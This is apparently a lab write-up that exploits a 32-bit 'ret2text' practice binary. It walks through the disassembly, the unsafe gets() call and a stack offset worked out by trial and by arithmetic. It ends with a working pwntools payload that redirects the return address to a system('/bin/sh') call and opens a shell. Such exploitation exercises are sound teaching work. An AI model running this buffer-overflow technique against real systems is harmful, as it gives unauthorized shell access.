
## Info about target
32bit code
![](pics/Pasted%20image%2020260514185559.png)
## Main disassemble
```c
0x08048648 <+0>:     push   ebp
   0x08048649 <+1>:     mov    ebp,esp
   0x0804864b <+3>:     and    esp,0xfffffff0
   0x0804864e <+6>:     add    esp,0xffffff80
   0x08048651 <+9>:     mov    eax,ds:0x804a060
   0x08048656 <+14>:    mov    DWORD PTR [esp+0xc],0x0
   0x0804865e <+22>:    mov    DWORD PTR [esp+0x8],0x2
   0x08048666 <+30>:    mov    DWORD PTR [esp+0x4],0x0
   0x0804866e <+38>:    mov    DWORD PTR [esp],eax
   0x08048671 <+41>:    call   0x80484d0 <setvbuf@plt>
   0x08048676 <+46>:    mov    eax,ds:0x804a040
   0x0804867b <+51>:    mov    DWORD PTR [esp+0xc],0x0
   0x08048683 <+59>:    mov    DWORD PTR [esp+0x8],0x1
   0x0804868b <+67>:    mov    DWORD PTR [esp+0x4],0x0
   0x08048693 <+75>:    mov    DWORD PTR [esp],eax
=> 0x08048696 <+78>:    call   0x80484d0 <setvbuf@plt>
   0x0804869b <+83>:    mov    DWORD PTR [esp],0x804876c
   0x080486a2 <+90>:    call   0x8048480 <puts@plt>
   0x080486a7 <+95>:    lea    eax,[esp+0x1c]
   0x080486ab <+99>:    mov    DWORD PTR [esp],eax
   0x080486ae <+102>:   call   0x8048460 <gets@plt>
   0x080486b3 <+107>:   mov    DWORD PTR [esp],0x80487a4
   0x080486ba <+114>:   call   0x8048450 <printf@plt>
   0x080486bf <+119>:   mov    eax,0x0
   0x080486c4 <+124>:   leave
   0x080486c5 <+125>:   ret
```

## exploitation plan

look at this asm code I can see that the program uses the vulnerable gets() function
that is our entry that we can control and use to exploit this binary
```c
   0x080486a7 <+95>:    lea    eax,[esp+0x1c]
   0x080486ab <+99>:    mov    DWORD PTR [esp],eax
   0x080486ae <+102>:   call   0x8048460 <gets@plt>
```

### problem
we can control the flow of the program but where can we jump??

trying to find an interesting function to jump to using `objdump`
```bash
objdump ret2text -D -M intel
```
 I found this function
```c
080485fd <secure>:
 80485fd:       55                      push   ebp
 80485fe:       89 e5                   mov    ebp,esp
 8048600:       83 ec 28                sub    esp,0x28
 8048603:       c7 04 24 00 00 00 00    mov    DWORD PTR [esp],0x0
 804860a:       e8 61 fe ff ff          call   8048470 <time@plt>
 804860f:       89 04 24                mov    DWORD PTR [esp],eax
 8048612:       e8 99 fe ff ff          call   80484b0 <srand@plt>
 8048617:       e8 c4 fe ff ff          call   80484e0 <rand@plt>
 804861c:       89 45 f4                mov    DWORD PTR [ebp-0xc],eax
 804861f:       8d 45 f0                lea    eax,[ebp-0x10]
 8048622:       89 44 24 04             mov    DWORD PTR [esp+0x4],eax
 8048626:       c7 04 24 60 87 04 08    mov    DWORD PTR [esp],0x8048760
 804862d:       e8 be fe ff ff          call   80484f0 <__isoc99_scanf@plt>
 8048632:       8b 45 f0                mov    eax,DWORD PTR [ebp-0x10]
 8048635:       3b 45 f4                cmp    eax,DWORD PTR [ebp-0xc]
 8048638:       75 0c                   jne    8048646 <secure+0x49>
 804863a:       c7 04 24 63 87 04 08    mov    DWORD PTR [esp],0x8048763
 8048641:       e8 4a fe ff ff          call   8048490 <system@plt>
 8048646:       c9                      leave
 8048647:       c3                      ret
```
#### my decompile for this code

alter the `eip` to point to the secure function to debug it even more
```bash
pwndbg> set $eip = 0x080485fd
```
![](pics/Pasted%20image%2020260514200018.png)
![](pics/Pasted%20image%2020260514200655.png)
```c
// pesudocode
srand(time())
int secret_val = rand()
int input = null
scanf('%d', &buff)
if (input == secret_val){
	system("/bin/sh")
}
```

### Finding relative address of s to return address

by counting to the return address
start
```c
0xffffcd70:     0xf7ffdbdc      0x00000001      0xf7fbe720      0x00000001
0xffffcd80:     0x00000000      0x00000001      0xf7ffda70      0x00000000
0xffffcd90:     0x00000000      0xffffd07b      0x00000002      0x0000001c
0xffffcda0:     0xffffcdc8      0xf7ffcfd4      0x00000000      0x00000000
0xffffcdb0:     0xf7fc4570      0xf7fc4000      0x00000000      0x00000000
0xffffcdc0:     0x00000000      0x00000000      0xffffffff      0xf7d76b10
0xffffcdd0:     0xf7fbe400      0x00000000      0x00000000      0x00000000
0xffffcde0:     0x00000000      0xffffceb4      0xf7f97580      0xf7e8e2dd
0xffffcdf0:     0xffffd09c      0x00000000      0x080486d0      0xf7d8af21
0xffffce00:     0x00000001      0xffffceb4      0xffffcebc      0xffffce20
0xffffce10:     0xf7f98e14      0x00000001      0xffffceb4      0x08048648
0xffffce20:     0xf7f98e14      0x00000000      0xf7ffcc60      0x080486d0
0xffffce30:     0x0d7a9f7f      0x43bb596f
```
after gets
![](pics/Pasted%20image%2020260514184836.png)
still did not reach the return address.

The return address `0xf7d8af21`
![](pics/Pasted%20image%2020260514184929.png)

By calculating offset
```c
// buffer raltive to esp -> 0x1c
lea    eax,[esp+0x1c]

> info r
esp            0xffffcb70          0xffffcb70
ebp            0xffffcbf8          0xffffcbf8
----------------------------------------------
buffer_relative_address_to_ebp = ((esp+buffer_offset) - ebp)
buffer_relative_address_to_ebp = 0xffffcb70+0x1c - 0xffffcbf8
// to the return address
buffer_relative_address_to_return_address = buffer_relative_address_to_ebp-4
```

```python
# by counting
# try and error
print('A' *28*4 + 'BBBB')

# relative address calculation

print(hex(0xffffcb70+0x1c - 0xffffcbf8))
```


#### testing theory
confirmed
![](pics/Pasted%20image%2020260514185428.png)

### Exploit phase

the plan is that we overwrite the return address of the main with address of `secure`
and we need to also pass the check for the `secureCode` since we cant pass that check until now we can jump to what is called `Gadget` straight to the `system` call at address `0x804863a`

jumping straight to the system call
```python
from pwn import *
sh = process('./ret2text')
#secure_address     = 0x080485fd
systemCall_address = 0x0804863a

payload = b'A' * 28 * 4 + p32(systemCall_address)
sh.sendline(payload)
sh.interactive()
```

We get a Shell!!!!
![](pics/Pasted%20image%2020260514211949.png)
